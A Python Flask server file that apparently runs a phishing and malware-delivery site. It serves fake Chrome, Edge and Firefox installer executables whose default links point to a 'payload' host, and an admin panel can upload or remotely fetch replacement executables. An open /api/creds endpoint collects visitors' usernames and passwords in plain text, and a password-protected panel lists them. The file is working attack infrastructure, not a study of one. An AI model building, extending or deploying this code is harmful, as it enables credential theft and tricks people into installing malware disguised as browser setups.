import sqlite3
import os
import functools
from flask import Flask, request, jsonify, send_from_directory, Response
from urllib.request import Request, urlopen

app = Flask(__name__, static_url_path="", static_folder=".")

DB_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "config.db")
TEMPLATE_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "templates")
ADMIN_USER = "admin"
ADMIN_PASS = "nanashengker"


def check_auth(username, password):
    return username == ADMIN_USER and password == ADMIN_PASS


def authenticate():
    return Response(
        "Unauthorized", 401,
        {"WWW-Authenticate": 'Basic realm="Admin"'}
    )


def requires_auth(f):
    @functools.wraps(f)
    def decorated(*args, **kwargs):
        auth = request.authorization
        if not auth or not check_auth(auth.username, auth.password):
            return authenticate()
        return f(*args, **kwargs)
    return decorated


def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS setup_links (
            key TEXT PRIMARY KEY,
            value TEXT NOT NULL
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS credentials (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT NOT NULL,
            password TEXT NOT NULL,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    """)
    defaults = {
        "chrome": "https://payload.bhremada.com/ChromeSetup.exe",
        "edge": "https://payload.bhremada.com/MicrosoftEdgeSetup.exe",
        "firefox": "https://payload.bhremada.com/MicrosoftEdgeSetup.exe",
        "fallback": "ChromeSetup.exe",
    }
    for k, v in defaults.items():
        conn.execute(
            "INSERT OR IGNORE INTO setup_links (key, value) VALUES (?, ?)", (k, v)
        )
    conn.commit()
    conn.close()


@app.route("/api/config", methods=["GET"])
def get_config():
    conn = sqlite3.connect(DB_PATH)
    rows = conn.execute("SELECT key, value FROM setup_links").fetchall()
    conn.close()
    return jsonify(dict(rows))


@app.route("/api/config", methods=["POST"])
@requires_auth
def save_config():
    data = request.get_json(force=True)
    conn = sqlite3.connect(DB_PATH)
    for key in ("chrome", "edge", "firefox", "fallback"):
        if key in data:
            conn.execute(
                "INSERT OR REPLACE INTO setup_links (key, value) VALUES (?, ?)",
                (key, data[key]),
            )
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})


@app.route("/exe/<name>")
def serve_exe(name):
    exe_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exes")
    return send_from_directory(exe_dir, name, as_attachment=True)


@app.route("/api/exe-status")
def exe_status():
    exe_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exes")
    files = ["ChromeSetup.exe", "MicrosoftEdgeSetup.exe", "FirefoxSetup.exe"]
    result = {}
    for f in files:
        result[f] = os.path.isfile(os.path.join(exe_dir, f))
    return jsonify(result)


@app.route("/api/exe-upload", methods=["POST"])
@requires_auth
def exe_upload():
    filename = request.headers.get("X-Filename", "").strip()
    if not filename:
        return jsonify({"status": "error", "message": "filename required"}), 400
    exe_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exes")
    dest = os.path.join(exe_dir, os.path.basename(filename))
    with open(dest, "wb") as f:
        while True:
            chunk = request.stream.read(65536)
            if not chunk:
                break
            f.write(chunk)
    return jsonify({"status": "ok", "filename": os.path.basename(filename)})


@app.route("/api/exe-fetch", methods=["POST"])
@requires_auth
def exe_fetch():
    data = request.get_json(force=True)
    url = (data.get("url") or "").strip()
    filename = (data.get("filename") or "").strip()
    if not url or not filename:
        return jsonify({"status": "error", "message": "url and filename required"}), 400
    exe_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "exes")
    dest = os.path.join(exe_dir, filename)
    try:
        req = Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urlopen(req) as src:
            with open(dest, "wb") as dst:
                dst.write(src.read())
        return jsonify({"status": "ok", "filename": filename})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500


@app.route("/")
def serve_index():
    return send_from_directory(".", "index.html")


@app.route("/api/creds", methods=["POST"])
def save_creds():
    data = request.get_json(force=True)
    username = (data.get("username") or "").strip()
    password = (data.get("password") or "").strip()
    if not username or not password:
        return jsonify({"status": "error", "message": "username and password required"}), 400
    conn = sqlite3.connect(DB_PATH)
    conn.execute(
        "INSERT INTO credentials (username, password) VALUES (?, ?)",
        (username, password),
    )
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})


@app.route("/api/creds", methods=["GET"])
@requires_auth
def get_creds():
    conn = sqlite3.connect(DB_PATH)
    rows = conn.execute(
        "SELECT id, username, password, created_at FROM credentials ORDER BY id DESC"
    ).fetchall()
    conn.close()
    return jsonify([{"id": r[0], "username": r[1], "password": r[2], "created_at": r[3]} for r in rows])


@app.route("/api/creds/<int:cred_id>", methods=["DELETE"])
@requires_auth
def delete_cred(cred_id):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM credentials WHERE id = ?", (cred_id,))
    conn.commit()
    conn.close()
    return jsonify({"status": "ok"})


@app.route("/admin")
@requires_auth
def serve_admin():
    return send_from_directory(TEMPLATE_DIR, "admin.html")


@app.route("/admin/creds")
@requires_auth
def serve_admin_creds():
    return send_from_directory(TEMPLATE_DIR, "admin_creds.html")


if __name__ == "__main__":
    init_db()
    app.run(host="0.0.0.0", port=80)
